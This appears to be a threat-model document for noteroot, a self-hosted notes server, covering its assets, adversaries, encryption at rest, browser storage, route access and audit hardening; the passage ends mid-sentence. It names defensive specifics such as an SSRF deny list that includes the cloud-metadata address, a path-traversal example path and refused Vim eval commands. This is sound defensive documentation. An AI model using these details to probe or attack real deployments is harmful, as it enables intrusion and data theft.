# Threat model

Scope: what noteroot defends against, what it explicitly does not, and the
consequences for design decisions elsewhere.

## Assets

| Asset | Loss impact |
|---|---|
| Note content (`vault/`) | High — irreplaceable |
| Note identity (frontmatter `id`) | High — links break without it |
| Resources (`resources/`) | Medium — usually recoverable |
| Secrets (integration tokens) | Medium |
| Notebook encryption password / unlocked key (opt-in, #93) | High — loss makes an encrypted notebook unreadable; exposure of the in-memory key exposes it |
| Git history | High — the primary recovery mechanism |
| `state.db` | Low — rebuildable |
| `ai-<slug>.db` (AI sidecar index, built, opt-in) | High — plaintext chunks, embeddings and question/answer text; same as the vault |
| AI sidecar token, provider key, proxy shared secret (built, opt-in) | High — the token reads the notebook, the key spends money, the secret opens the sidecar |

## Adversaries

1. **Network attacker** — mitigated by Traefik TLS. Assumes a valid cert chain.
2. **Unauthenticated internet** — mitigated by forward-auth or, without a
   proxy, by the built-in login mode (below). Only `/healthz`,
   `/readyz`, the static shell and, in login mode, `auth/session` and
   `auth/login` are open, and they expose nothing sensitive;
   `POST /hooks/{slug}/{name}` is reachable but HMAC-signed. See "Route
   access" below. A client that reaches noteroot without going through the
   proxy can forge `X-Auth-User`; `NOTEROOT_TRUSTED_PROXIES` closes that.
3. **Disk theft / decommissioned hardware** — partially mitigated. LUKS at
   rest is the operator's job. A notebook with encryption at rest enabled
   (#93, [ADR 0004](adr/0004-encryption-at-rest.md)) stores its notes and
   local attachments as ciphertext, so a stolen disk, volume snapshot or
   backup does not yield them without the notebook password. Everything
   not encrypted (see "Encryption at rest" below) and every notebook that has
   not opted in remains plaintext; backups of a non-encrypted notebook are
   plaintext files. A scheduled backup shipped to S3 leaves as it sits on
   disk: ciphertext for an encrypted notebook, plaintext for any other, so
   use an encrypted notebook or bucket-side encryption where that matters.
4. **Malicious or buggy plugin** — sandboxed Lua, declared permissions,
   read-only by default, no filesystem, no `os.execute`, no network
   access at all, audit log, per-plugin circuit breaker.
5. **Accidental user error** — trash instead of unlink, git history, conflict
   copies, no destructive merges, dry-run imports.
6. **Bugs in our own code** — atomic writes, bounded failure domains,
   per-notebook isolation (server-side circuit breaker after repeated
   5xx failures), quarantine over repair.
7. **Malicious imported note content** — a plain-markdown note import can
   reference an attachment by an external URL, making its fetch
   (`POST /n/{slug}/resources/fetch`, #107) the only outbound request in
   the codebase whose target comes from content rather than admin config
   (Karakeep/Slink/S3/webhooks all dial addresses an operator typed into
   config). Mitigated by a dedicated SSRF guard: the dial is checked
   against the DNS-resolved IP, not the hostname, immediately before
   `connect(2)` (defeats DNS rebinding), rejecting loopback/private/
   link-local (including the `169.254.169.254` cloud metadata address)/
   unspecified/multicast ranges; redirects are never followed.
   Foreign archive import (#140) is another untrusted-input path: archives
   are extracted with entry-count/size limits (10000 / 50 MiB each / 2 GiB
   total), path traversal, absolute and duplicate names are rejected,
   symlinks are ignored, password-protected archives are refused, and
   nothing is written to the notebook for a rejected archive.

## Explicitly out of scope

- **Hostile server operator, or a compromised running server.** We are the
  operator. This is the primary reason `zk` (zero-knowledge) is deferred. It
  also bounds encryption at rest: while a notebook is unlocked, its key and
  plaintext are in server memory and anyone who controls the process (or can
  read its memory) has them.
- **Multi-user isolation.** One user, one trust domain.
- **Public sharing.** Everything is private; note and resource routes require auth.
- **Supply chain.** Go modules are pinned via `go.sum` but not vendored.
- **Side channels.** No defence against timing or cache attacks.

## Consequences

- `zk` is deferred. Per-notebook encryption at rest (below) plus encrypted
  storage for everything it does not cover is the answer for the stated
  adversary set. Revisit if the server moves to a shared host.
- Backups are plaintext unless the notebook has encryption at rest enabled;
  then new backups of an unlocked notebook are sealed (ciphertext) and the
  scheduler's backup of a locked notebook holds ciphertext commits only. Keep
  backups of other notebooks on encrypted storage.
- Offsite backups (#267, #46, [architecture.md](architecture.md) §11). With S3
  configured, the scheduled sweep ships backup files exactly as they sit on
  disk. An encrypted notebook's backup therefore leaves as ciphertext only: no
  plaintext note content, and no key or password, is sent. A locked encrypted
  notebook's backup is not sealed, so it is not shipped (status `skipped`,
  reason `not_sealed`). A plain notebook's backup leaves as plaintext, as its
  notes are plaintext on disk; the bucket operator can read it, so protect the
  bucket or use an encrypted notebook. The manifest (file names, sha256
  values and, with a signing key, an HMAC) is stored in the clear, as on disk.
  Each remote object is read back and its hash compared before the backup
  counts as offsite. Retention removes only objects named like backup objects
  under the notebook's own backup prefix. Logs and the status carry reason
  classes only, never the remote error text, URL, signature, credential,
  bucket or key. The S3 credentials stay a server secret, as for attachments.
  Not covered: restoring from S3, and manual backups, which are not shipped.
- Backup tamper evidence (#265, [architecture.md](architecture.md) §11). The
  sha256 hashes in a backup manifest do not stop someone who can write the
  backup directory from changing a file and rewriting its hash. With a backup
  signing key configured (`NOTEROOT_BACKUP_SIGNING_KEY` or
  `NOTEROOT_BACKUP_SIGNING_KEY_FILE`, at least 32 bytes, separate from note
  encryption keys and authentication secrets), each manifest carries an
  HMAC-SHA256 and the restore drill fails with `signature_mismatch` when it does
  not verify.
  - *Protects against:* an attacker who can write the backup directory but does
    not hold the key: they cannot forge a manifest that verifies, so a swapped
    bundle or state file with a rewritten hash is caught.
  - *Does not protect against:* an attacker who holds the key, who can sign a
    forged manifest; deletion of backups; and manifests written without a key,
    which read as `unauthenticated` (reported, not a failure) and are only
    checked by their sha256 hashes. A signed manifest checked with no key reads
    as `unverified`.
  - *Rotation:* backups signed with the old key read as `mismatch` under the
    new one; keep the old key to verify them. Encryption convert and decrypt
    re-sign a manifest only when the configured key is the one that signed it,
    otherwise the signature is dropped (`unauthenticated`).
  - The key is held in process memory, used through private copies that are
    zeroed after use, and never logged, written to a backup or returned by an
    API. Keep it out of the backup directory and the backed-up volume.
- Encryption at rest (#93, [ADR 0004](adr/0004-encryption-at-rest.md)) is an
  opt-in, per-notebook control and **not** the content lock (a UI gate; the
  bytes stay plaintext).
  - *Protects against:* theft of the disk, a volume snapshot or a backup of
    the notebook's files taken after enable. Notes (vault and trash) and
    local resource blobs are XChaCha20-Poly1305 ciphertext; the key is
    derived with argon2id from a password that is never stored, only a key
    check (HMAC) is. Tampering, reordering, truncation and cross-file moves of
    ciphertext are detected. A wrong password is distinguishable from
    corruption; unlock attempts are throttled (5 failures per minute).
  - *Does not protect against:* a compromised or hostile running server
    while the notebook is unlocked (plaintext and key are in memory; the key
    is dropped on lock or restart); anyone who obtains the password.
  - *Also covered (phase 2):* pre-enable git history (kept as an encrypted
    archive; later commits hold ciphertext), the search index (memory only,
    never on disk), the thumbnail/poster cache (ciphertext; ffmpeg sources
    only in `/dev/shm`), backups (converted on enable, sealed afterwards) and
    staged transfers (wiped on enable and lock). A sweep test asserts no file
    or git object in the notebook contains a planted marker after enable.
  - *Opaque names (ADR 0006, #192):* notes are random ids on disk with
    names, folders and mtimes inside the sealed headers; sizes are bucketed;
    `state.db` paths and upload names are sealed; the audit log, log lines
    and git commit messages carry no note paths. The per-folder emoji/color
    preferences file (`.notebook/folder-prefs.json`) names folders and is
    sealed with the notebook key; a locked notebook answers 423 for it,
    never an empty list; enable seals an existing file, decrypt restores it
    (found by the #211 sweep). The saved-search collections file
    (`.notebook/collections.json`, #259) holds user-written names and queries
    and is sealed the same way.
  - *Still visible by design:* the number of notes, bucketed sizes, coarse
    write and commit timing, equal names being visibly equal inside
    `state.db`; plugin and integration config and `platform.db` (webhook
    secrets); plugin KV values and integration config can hold whatever a
    plugin or integration stores, including paths (out of scope for the
    layout); S3-backend blobs (not converted; use S3 SSE); an unlocked
    browser session caches notes (the offline cache is purged on enable and
    lock); an export of an unlocked notebook is plaintext by user choice.
    Notebooks encrypted before this release keep plain names until converted
    on request (#218, Settings → Encryption → "Hide file names…"). Freed disk blocks of deleted plaintext files are
    not securely wiped (filesystem/SSD dependent), and the in-memory index is
    freed, not zeroed, on lock.
  - *Operational:* a forgotten password is unrecoverable; there is no key
    rotation or password change yet. `noteroot decrypt` makes a plaintext
    copy offline and so must be run on trusted storage. Passwords and keys
    are never logged (tested); a conversion failure names only a
    notebook-relative path.
- The identity map is derived, so corrupting it degrades to git-based repair
  rather than breaking links outright.
- Plugins are untrusted by default even though we write them — the sandbox is
  cheap and removes a class of "which plugin did that" debugging.
- Cross-site request forgery is blocked by content-type and origin checks on
  every mutating route; no CORS is ever granted and the app mints no ambient
  cookie, so a malicious page cannot ride a forward-auth session into a write.
- Folder create/move/delete mutate many notes at once and therefore exist only
  on the session surface (CSRF-gated like every other mutation), never on the
  token API where a path-qualified scope cannot describe a whole subtree. The
  UI renders every server- and user-supplied string with `textContent`;
  folder colors are validated as `#rrggbb` before they reach a style.
- A bearer token's path qualifier (`note:write:projects/*`) is matched against
  the normalized path, the same one the vault resolves, never the raw
  `?path=` value. `projects/../a.md` therefore cannot satisfy it, and a path
  that cannot be normalized matches no qualified grant, so a qualified token
  stays inside its subtree.
- Every response carries a Content-Security-Policy (`default-src 'none'`,
  `script-src 'self' 'wasm-unsafe-eval'`,
  `style-src 'self'`, `frame-ancestors 'self'`; full header in
  [architecture.md](architecture.md) §13–15). `'wasm-unsafe-eval'` is a
  deliberate, narrow allowance: the browser cannot compile vim.wasm without
  it, and it permits WebAssembly compilation only — JavaScript `eval` and
  inline scripts stay blocked, so the sanitizer is still backed by a policy
  that refuses injected script. `frame-ancestors 'self'`/
  `X-Frame-Options: SAMEORIGIN` (not `'none'`/`DENY`) are a deliberate,
  narrow allowance too: a note's PDF embed is a same-origin `<iframe>` and
  Firefox's built-in PDF viewer refuses to render inside a frame that
  disallows all framing, even same-origin (#121); a third-party page can
  still not embed noteroot.
- Offline reading (#118) leaves plaintext copies of every note, tree and
  resized image opened in a browser in that browser's Cache Storage. They
  are served by the service worker without contacting the server, so
  forward-auth is not consulted for them, and they outlive the session
  until Settings → Offline → *Clear cache* or the browser's own site-data
  clearing removes them. Content behind a content lock is the exception: the
  server marks every response it serves from behind an opened lock
  (`X-Noteroot-Offline-Cache: deny`, also on a tree that lists an opened
  folder's contents, and on every read from a notebook with encryption at rest, #324) and the worker never keeps those, a `423` evicts what
  that request cached earlier, and engaging or re-engaging a lock purges the
  whole notebook's copies — so locked content is not readable offline at
  all. Otherwise the posture is that of
  adversary 3: whoever holds the device's browser profile holds what was
  read on it. Originals, exports and backups are never cached. Offline
  editing (#148) also keeps plaintext note copies and queued edits in
  IndexedDB; see "Browser data at rest" below.
- Error bodies and log lines are treated as a disclosure channel (#132). A
  server-side failure answers with a fixed message (`store failed`,
  `backup failed`, …, plus `no space left on device` or `timed out` when that
  is the cause) and the full error goes to the log, tied to the response by
  `X-Request-Id` — an arbitrary error's text carries filesystem paths.
  Request URLs inside errors are cut to `scheme://host` before they are
  logged or returned, because the URL is often the credential: a presigned
  S3 link (signature, access key id), an integration's hook URL, an import
  attachment's fetch target. The Debug traces follow the same rule — an S3
  trace never carries the query string, a search trace only the query's
  length. A failed plugin command answers a fixed `plugin command failed`
  (plus `timed out` / `no space left on device` when that is the cause); the
  Lua error text is logged at Error with `plugin`, `command`, `notebook` and
  `request_id`, and is not part of the API contract. Archive read errors on
  import follow the same rule: format errors (gzip, tar, flate, unexpected
  EOF, body too large) keep the library's text, I/O errors answer `read
  failed`. See [architecture.md](architecture.md),
  "Logging".
- The log is also somewhere untrusted text lands, so what reaches it is
  bounded and attributed honestly. The request log's `user` is only an
  identity forward-auth or a bearer token established, never a raw
  `X-Auth-User` header on a route nothing authenticates or in auth mode
  `none`; `ip` is what `X-Forwarded-For`/`X-Real-IP` claim and is a claim unless
  `NOTEROOT_TRUSTED_PROXIES` is set: then the headers count only from a
  listed peer, `X-Forwarded-For` is read right to left skipping trusted hops
  (the first untrusted hop is the client), and any other peer's headers are
  ignored, `ip` falling back to the peer. `remote_addr` is the peer that
  actually connected. `POST /api/v1/client-errors` writes
  browser-supplied text into the server log and, through the recent-errors
  ring, into the diagnostics bundle: it requires the same access as any
  mutation (forward-auth, CSRF checks), accepts one small fixed JSON shape
  (8 KiB body; message clipped to 2048 bytes, page to 256), is limited to 30
  requests per minute server-wide, and its text is JSON-escaped in the log
  and quoted in `recent-errors.log`, so a report can neither forge a log
  line nor flood the log. 4xx request lines (429 included) are limited to 20
  Warn lines per minute per connecting peer (table bounded at 1024 peers), so
  a client cannot flood the log with failed requests; the excess drops to
  Debug, 401, 403 and 5xx are never limited, and the drop is announced once. A Lua plugin's `print` is bounded the same way
  (4096 bytes per call, 50 lines per second per plugin).
- Trusted proxies (#133). `NOTEROOT_TRUSTED_PROXIES` unset trusts every
  peer — the legacy behaviour, kept so existing deployments do not break; it
  is recommended to set it in forward mode. Set, an `X-Auth-User` from an
  unlisted peer is not an identity: the request answers 401 and is logged at
  Warn with `forwarded_identity_ignored=true`. `none` trusts no peer.

## Browser data at rest (#158)

What a browser keeps of the vault, for how long, and what clears it. The
mechanics are in [ADR 0009](adr/0009-offline-editing-and-sync.md); the
policy code is `web/lib/offline-policy.js`.

| Where | What | How long | Cleared by |
|---|---|---|---|
| Cache Storage `noteroot-offline-v2` (service worker, #118) | notes, tree, tags, folder prefs and resized images as served; the bodies are sealed with the device key since 0.7.0 (#357), the request URLs (note names) and the response headers stay readable. Without the key (no WebCrypto) nothing is kept | until cleared; no expiry | Settings → Offline → *Clear cache*, sign-out, a lock engaged on the notebook (that notebook's entries), the browser's site-data clearing |
| IndexedDB `noteroot-offline` (#157): `blobs` | images pasted or dropped while offline: the bytes sealed with the device key or the passphrase key (AES-GCM; never in localStorage, the service worker cache or a log), the name, sha and type sealed, the notebook, size and timestamps in clear | until uploaded (the bytes are freed at once; metadata, still sealed, stays 7 days so a late autosave can still be rewritten, and goes with the rest on sign-out; a text holding a queued image's `nr-upload:` token is never sent, by the page's save, by `createNote`, or by replay; after the 7 days the token is plain text again, so a stray copy that still holds one would show a broken image, nothing more; the sync panel's keep-as-new-note turns the tokens into plain text first); at most 10 MiB per image and 50 MiB per device, images only (magic number checked, SVG refused) | upload, **Discard**, sign-out, lock, encrypt and delete of the notebook (they list "N queued images" in the warning), *Clear cache* only after its confirmation; a passphrase change or removal re-seals them |
| IndexedDB `noteroot-offline` (#150): `notes`, `tree`, `outbox`, `conflicts` | the local copy of notes the browser has seen, edits waiting to sync, unresolved conflicts | a clean copy until sign-out, Settings → Offline → Clear cache, a notebook lock or encryption, or exclusion (nothing evicts clean copies on its own); a dirty copy and an outbox entry until they sync or the user discards them | sign-out (everything; another tab drops its clean copies when it hears of it, and keeps unsynced work), notebook delete (also its Cache Storage entries), enabling or locking encryption (that notebook's records), a content lock or re-lock (the locked folder's, note's or notebook's records), the browser's site-data clearing |
| localStorage `nr.pad.*` crash pad | unsaved editor text, sealed with the device key since 0.7.0 (#357; the key name with the note path, the tab id and the time stay readable; on a page without WebCrypto the pad stays plain, and where the key cannot be set up no pad is written): no pad is written for a note known to be encrypted, locked or excluded (an existing one is cleared). A notebook not yet verified (first visit, after sign-out, new profile, encryption status unreachable) still gets a pad so an unsaved edit survives a page hide or crash, and the check is retried in the background. Residual risk: a notebook that is encrypted but not yet known to be keeps a pad until the encryption status is learned, then the pad is cleared | until saved, discarded or imported into the store; an expired session keeps it (unsynced work) | the editor, `clearDrafts`, explicit sign-out and another tab's sign-out (all pads), a notebook or note becoming locked, encrypted or excluded (`clearDraftsIn`: that scope's pads) |
| localStorage `nr.*` preferences | UI settings, templates, last-opened note per notebook | until cleared | the browser's site-data clearing |

Limit (#326): the marker `nr.offline.plain` (notebooks once found neither locked
nor encrypted) cannot notice, while the device is offline, that a notebook was
locked or encrypted elsewhere. Edits made offline to such a notebook are kept
in plaintext in the local store until the next online contact clears them.
Accepted, see ADR 0009 (Exclusions). Pads are not counted in the sign-out
warning about unsynced changes (the pad of a note that was being typed is
normally also a dirty copy in the store, which is counted). A crash pad of a tab that is still typing
(written less than 30 s ago) is not imported by another tab.

- **Never stored.** A response with `X-Noteroot-Offline-Cache: deny` or a
  `423` is not written to Cache Storage (the service worker) nor to the local
  note store (`storeFetchedNote`), and an earlier clean copy of that note is
  removed. A notebook, folder or note that is locked, or a notebook with
  encryption at rest enabled, is *excluded*: an offline edit of it is refused
  with an explanation and nothing is queued (`isOfflineEligible`,
  `assertOfflineEligible`). Ciphertext and locked plaintext never enter the
  local note store. The `deny` header is sent only for content locks (the
  server does not send it for an unlocked encrypted notebook), so the service
  worker's read cache still keeps notes opened while an encrypted notebook is
  unlocked (cleared on lock, enable and sign-out above). The exclusion list is kept in memory only, because the paths of
  protected items must not sit in clear in localStorage; it is rebuilt from
  the notebook list (locked notebooks), the encryption status of the open
  notebook and every response. An encrypted notebook that has not been opened
  since the page loaded is excluded once its status is read or a denied
  response is seen.
- **Clearing is explicit and warned.** Sign-out, a lock or encryption taking
  effect, and a notebook delete count the unsynced work (dirty copies, queued
  operations, conflicts) first and ask before discarding it; declining stops
  the action. Records are removed after the server has accepted the action, so
  a refused lock or a failed sign-out keeps the data. A store that cannot be
  opened or read never blocks the action it guards.
- **Shared devices.** Sign-out is the control: it removes the local store,
  the outbox and the read cache. A session that the server reports as expired
  removes the read cache and the clean copies (#346) but keeps unsynced edits, which
  would otherwise be lost (ADR 0009); it is only noticed online, so a browser that
  stays offline after the session ended still holds its copies, and a user who never
  signs out and never reconnects leaves the data on the device, as with any logged-in
  web app. On a
  shared or borrowed browser, sign out, or use a private window.
- **Protection of the stored records.** Since 0.6.0 the IndexedDB records
  (note text, paths, queued operations, conflicts, the tree) are sealed with
  AES-GCM under a non-extractable device key (`lib/device-codec.js`, ADR 0009).
  A copy of the profile files or a disk image shows ciphertext. It does not
  defend against script in the page, a DevTools session of the signed-in user, or
  malware that runs the live profile, all of which can use the key. On a page
  that is not a secure context (plain http) there is no WebCrypto, the store is
  plain and Settings → Offline says so. The notebook name, the record states, the
  operation ids and the timestamps stay readable next to the ciphertext. A
  profile writer can move or replay sealed payloads or add plain records (no AAD, no
  signature); that attacker can already act as the user, the server checks every
  request, so it is accepted. Old IndexedDB log segments may keep earlier plain text
  until the browser compacts them. If the key is lost the unreadable records are
  removed and the page says so. Since 0.7.0 (#357) the bodies the service
  worker keeps in Cache Storage and the crash pads in localStorage are sealed under
  the same key (`lib/cache-seal.js`, `lib/pad-store.js`): no note text is readable
  there. What stays readable: the request URLs of cached entries and the
  localStorage key of a pad, so note names; response headers (type, modification
  time); a pad's tab id and time. A pad is sealed asynchronously, so the write
  of a page hide is best effort: it starts when the tab becomes hidden (earlier
  than `pagehide`), and the write 500 ms after the last keystroke is the safety
  net. An older plain `noteroot-offline-v1` cache is deleted by the new worker on
  activate, and again on sign-out, Discard and Clear cache. The worker never creates the key: until the page has set it up
  once, nothing is cached. An optional passphrase lock (#356, `lib/passphrase-lock.js`) replaces
  the device key by one derived from a passphrase (PBKDF2-SHA-256, 600 000 rounds,
  random salt) that is typed once per tab and never stored: the key database keeps
  the salt, the rounds and a sealed check value. It protects a shared computer
  against someone who copies or inspects the profile; it does not stop script in
  an unlocked tab (it can use the key), and a weak passphrase can be guessed
  offline against the check value, which the rounds only slow down. With the lock
  on there is no device key, so no read cache is kept at all; a locked tab
  neither reads nor writes local data or drafts. A switch re-seals records and pads
  before the old key is deleted and is resumable; a forgotten passphrase is not
  recoverable and the local data is removed. Known limit: another tab that has not
  heard of the switch yet can still write a record or draft under the old key in
  the moment before it is deleted; such an item becomes unreadable (it is removed
  and counted at the next start), so switch with one tab open.
- **XSS and CSP.** Script running in the page's origin can read the store, the
  caches and any key held by the page. The sanitising of rendered notes and the
  CSP (#130) are the controls, and the CSP is only a partial one:
  `script-src` allows no third-party origin (highlight.js and Mermaid are served
  from `/lib/vendor/`, pinned at 11.13.0 and 11.17.2, #345) but allows
  `'wasm-unsafe-eval'`, and
  `img-src` allows only this server, `data:`, `blob:`, the Slink origin and the
  hosts in `NOTEROOT_IMAGE_HOSTS` (#346; before 0.6.0 any `https:` host was allowed,
  so a note could make the browser contact another host; `*` restores that). An
  injected script is still not contained by the CSP's other limits alone, and an
  image URL on an allowed host can still carry data in its query string.
  The same-origin policy keeps other sites out; nothing here defends against
  an extension or malware with access to the profile.

## Route access

Audited by `internal/httpapi/route_audit_test.go`, which parses `server.go`
(#134):

| Routes | Access |
|---|---|
| `GET /healthz`, `GET /readyz`, static shell `/`, `GET /api/v1/auth/session`, `POST /api/v1/auth/login` | open (login is throttled and answers 404 outside login mode) |
| `POST /hooks/{slug}/{name}` | open to the network, HMAC-signed (bad/missing signature rejected, unknown hook 404) |
| `/api/v1/n/{slug}/...` | bearer token with scopes |
| everything else, including `GET /api/v1/notebooks` and `POST /api/v1/auth/logout` | forward-auth, or a valid session cookie in login mode (+ CSRF checks on mutations) |

`GET /api/v1/notebooks` requires auth because slugs, names and lock state are
metadata about notes, and behind forward-auth the browser carries the identity
anyway. Unauthenticated callers (monitoring) get 401; use `/readyz`.

- Login mode (#88, [ADR 0005](adr/0005-login-auth-mode.md)). A single user
  signs in with a password kept only as an argon2id hash (env or hash file;
  `noteroot hash-password` reads stdin, 12 characters minimum; no plain
  password variable, and boot errors never print the hash). `X-Auth-User` is
  ignored, so a forged or mis-set header signs nobody in. Sessions are opaque
  256-bit tokens in an `HttpOnly`, `SameSite=Strict` cookie (`Secure` over
  HTTPS); the server stores only their SHA-256, in memory, so a memory dump
  or log yields no usable cookie and a restart revokes everything. Idle 8h
  sliding, absolute 7d. Brute force: failures are throttled at 5/min per
  client IP and 30/min overall, checked before the password (a throttled
  client pays no argon2 cost and learns nothing); verification time and the
  `401` text are the same for a wrong user and a wrong password; there is
  no per-account lockout, so nobody can lock the owner out for more than a
  minute. CSRF: `SameSite=Strict`, the content-type and Origin/Referer checks,
  and a cookie-authenticated write with neither `Origin` nor `Referer` is
  `403`. Log lines record outcome, IP and request id, never the password, hash,
  token or typed user name. Bearer API tokens are separate and are not a UI
  session. Residual risk and operator duties: TLS is the operator's job (over
  plain HTTP the password and cookie are readable on the wire, and the cookie
  lacks `Secure`); single user only, no roles; a lost password is reset by
  setting a new hash and restarting (whoever controls the environment controls
  the account); `X-Forwarded-For` feeds the per-IP throttle and is trusted
  only per `NOTEROOT_TRUSTED_PROXIES` (unset trusts every peer, so a client
  could dodge the per-IP limit, though not the overall one).
- `/healthz` stays unauthenticated, accepting that it reveals that the service
  is running.

## Audit hardening (0.5.0)

- Forward-auth with `NOTEROOT_TRUSTED_PROXIES` unset trusts every peer, so
  anyone who can reach the port directly can send `X-Auth-User`. Startup now
  logs a Warn ("insecure configuration"); set the variable to the reverse
  proxy's address(es).
- The login throttle is keyed on the real peer address unless the peer is a
  configured trusted proxy; a rotating `X-Forwarded-For` no longer buys a
  fresh budget.
- Auth mode `none` rejects (421) requests whose `Host` is not
  localhost/loopback, the listen host, the host of a `NOTEROOT_PUBLIC_ORIGIN`
  entry (comma list) or listed in `NOTEROOT_ALLOWED_HOSTS` (deprecated); a
  first `X-Forwarded-Host` counts only if `NOTEROOT_TRUSTED_PROXIES` is set, the peer is in it and the value is such a
  listed host (unset, a rebinding page could forge the header, so it is ignored; trusting a peer the browser itself
  connects from, such as loopback or a co-located gateway, weakens this guard, so use an auth mode other than
  `none` there); only host names are compared (port
  ignored, the origin check handles ports); with a wildcard listen address any IP
  literal is accepted. The health probes are exempt. This blocks DNS rebinding.
- Scoped tokens: a note move authorizes both `from` and `to` against the grant.
- Attachments: media types are parsed (parameters ignored); only passive types
  (png, jpeg, gif, webp, avif, bmp, pdf, text/plain, allowlisted audio, video/*) are
  served inline, everything else is `application/octet-stream` with
  `Content-Disposition: attachment`; the resource route sends `nosniff` and
  `Content-Security-Policy: sandbox`. Attachments and thumbnails of encrypted
  or content-locked notebooks are `Cache-Control: no-store`.
- Export/import staging files are 0600 in 0700 directories; an encrypted
  notebook's export is deleted after its first full download.
- `Strict-Transport-Security` is sent whenever the request is known to be TLS.
- The fetch-resource SSRF guard also refuses CGNAT, 0/8, 192.0.0/24,
  198.18/15, 240/4, NAT64 and documentation ranges.
- Inbound webhooks (the `/hooks/{slug}/{name}` POST route): a sender that can
  add `X-Noteroot-Timestamp` signs `<timestamp>.<body>`; the timestamp must be
  within 5 minutes of the server clock and the same signature is refused a
  second time within that window (a bounded in-memory set per hook, lost on
  restart). Accepted limit: a sender that cannot add a timestamp (GitHub's
  `X-Hub-Signature-256`, or a body-only `X-Noteroot-Signature`) has no replay
  protection, so a captured request can be replayed until the secret is
  rotated; send the timestamp where you can. Bad-signature answers are
  throttled per client address (same peer/trusted-proxy keying as the login
  throttle, IPv6 by /64) and per hook: 10 per minute, then `429` with
  `Retry-After`, checked before any signature work; successful deliveries do
  not count and the table is bounded. Only real signature mismatches and
  unparseable timestamps count: a replay or an out-of-window timestamp still
  answers `401` but does not feed the throttle, since a legitimate sender
  retrying is not an attacker. The budget is shared by every client that
  arrives from one address (NAT, a reverse proxy that is not configured as
  trusted, an IPv6 /64) for the 1-minute window, so one noisy or hostile
  neighbour can lock the others out of that hook for up to a minute. The replay
  set holds at most 4096 entries per hook; when it is full of live entries a
  timestamped delivery is refused with `401` until entries age out (5 minutes).
  That needs about 13 signed deliveries per second sustained to reach. An unknown notebook, an unknown hook and
  a hook with no secret answer the same `404`, so only a hook that exists and
  has a secret can be told apart (`401`/`429`), by someone who holds no
  secret and gets ten guesses a minute.

## Plugin sandbox limits and diagnostics (#346)

The VM context stops Lua instructions, but one call into a Go string function is
opaque to it. `internal/plugins/limits.go` therefore closes the ways a plugin
could still take the host down: `string.rep` refuses a result over 8 MiB,
patterns longer than 256 bytes or whose worst case (subject length to the power
of the number of unbounded quantifiers) exceeds 10^10 steps are refused by
`find`, `match`, `gmatch` and `gsub` (a plain `find` is exempt), `string.format`
refuses widths and precisions over four digits, and `string.dump` is removed. A
watchdog cancels an invocation whose heap growth exceeds 512 MiB (the heap is
process-wide, so this is a backstop, not an accounting); the plugin is torn down
and rebuilt like after a timeout and the call fails with "plugin memory limit
exceeded". Tables crossing the plugin boundary are limited to 64 levels, so a
self-referencing table is an error, not a stack overflow of the host. The
diagnostics bundle writes the goroutine dump with `debug=1`, which prints no call
arguments (`debug=2` would put the first bytes of values such as a notebook key
into the bundle). Not covered: a plugin can still use CPU up to its timeout, and
the circuit breaker is the only control against repeated abuse.

## Backup, unlock and Vim audit fixes (#346)

- **Backup signing.** With a backup signing key configured, a manifest without a
  signature now fails the restore drill (`signature_missing`): stripping the HMAC
  can no longer turn a forged manifest into an "unauthenticated" pass. Without a
  key an unsigned manifest is still reported as unauthenticated and the drill
  continues. The drill hashes the working copy it then uses, not the source, so a
  file cannot change between the check and the use. New bundle and state files are
  mode 0600.
- **Unlock throttle.** The failed-password counter is taken before the slow key
  derivation (and given back on success), so parallel guesses can no longer all
  pass a check that none had recorded. The request's password copy is zeroed.
- **Vim.** The editor refuses the JavaScript evaluation requests Vim can make
  (`:jsevalfunc`, `:eval` through a vimrc imported with the preferences) instead of
  relying on the CSP alone.

## Vendored D2 (#353)

`web/lib/vendor/d2/index.js` is the unmodified browser build of d2.js 0.3.0
(MPL-2.0): a WebAssembly engine run in a blob worker, which the existing CSP
(`worker-src 'self' blob:`, `'wasm-unsafe-eval'`) already allows; no CDN. Notes are
untrusted input to it, so its output is never put into the page: the SVG is shown
through an `<img>` with a data URL, where scripts do not run, links are inert and
nothing is fetched from another host (a remote icon is a normal blocked image, see
`NOTEROOT_IMAGE_HOSTS`). A source over 100,000 characters is not rendered, and a
layout that takes longer than 15 seconds is abandoned and the worker restarted, so
a note cannot hang the tab. The engine is large third party code: it is pinned to an
exact version, checked byte for byte against the npm package at upgrade time, and
loaded only for notes that contain a `d2` block.

## Offsite backup flow audit (#346)

- **Manifest text.** A backup manifest's `errors` list holds the step name only
  (`git bundle`, `vacuum into`, ...); the underlying error text, which can name local
  paths and files, goes to the server log and never to the object store.
- **Plaintext after encryption.** Offsite backups taken while a notebook was plain are
  not kept for their retention period once it is encrypted: when the conversion
  finishes they are purged object by object, judged by their own ciphertext header,
  and a marker file (`offsite-purge-plaintext`) repeats the purge after every
  successful shipment until it has completed. A locked encrypted notebook ships
  nothing (`skipped`, `not_sealed`).
- **Ship against rename and delete.** Renaming or deleting a notebook waits for a
  running shipment or platform snapshot, and both re-check the registry under that
  gate, so nothing is written under a prefix that is being moved or removed (the
  answer is `skipped`, `notebook_gone`). The gate is in-process: a second server
  process on the same store is not covered.
- **Restore limits.** A platform snapshot that decrypts to more than 2 GiB is
  refused; a git bundle restore fetches with `fetch.fsckObjects` on.
- **Accepted:** the git ship manifest and bundles are not covered by the backup
  signing key (the store's access control is the boundary); the declared bundle size
  limit is 64 GiB; an unsigned manifest still lets the drill report
  "unauthenticated" when no key is configured; the signing key is used both as
  an HMAC key and as input to the platform snapshot key derivation; restoring a
  platform snapshot checks for an existing file and then renames (not atomic).

## PDF reader pane (#364)

The pane frames a PDF in the app's origin, so what may be framed is limited on
both sides. The client opens only a same-origin `/n/<notebook>/resources/<64 hex>`
of the open notebook (`pdfSrc`), also when it comes back from `localStorage`
(a tampered `nr.pdfPane` record is ignored); `javascript:`, `data:`, other
origins, other notebooks and app pages are refused. The frame sends no
referrer. The server serves only `application/pdf` inline from that route as a
non-HTML type under `nosniff`; every other type (html, svg, script, unknown) is
a download with a sandbox CSP, so an attachment cannot become a same-origin
document. The browser's own PDF viewer runs the document. The pane adds no
script origin and no new CSP source (`frame-src 'self'` already holds); the
remembered document is the resource path only (not the attachment's name, which
is note text), is cleared on sign-out, and is restored only once a locked or
encrypted notebook is open; locking a scope or the notebook closes the pane.
Protected and encrypted notebooks serve the resource under the same checks as
any attachment.

## Moving notes to object storage (#358)

The move reads the notebooks' files and writes them to the configured object
store with the server's own credentials, so it adds no new network peer and no
new credential. Only the owner's authenticated, CSRF-protected requests start it
(`confirm` is required), the plan and the progress carry counts and reason codes
only (no key, endpoint or bucket), and writes answer 423 while it runs so the
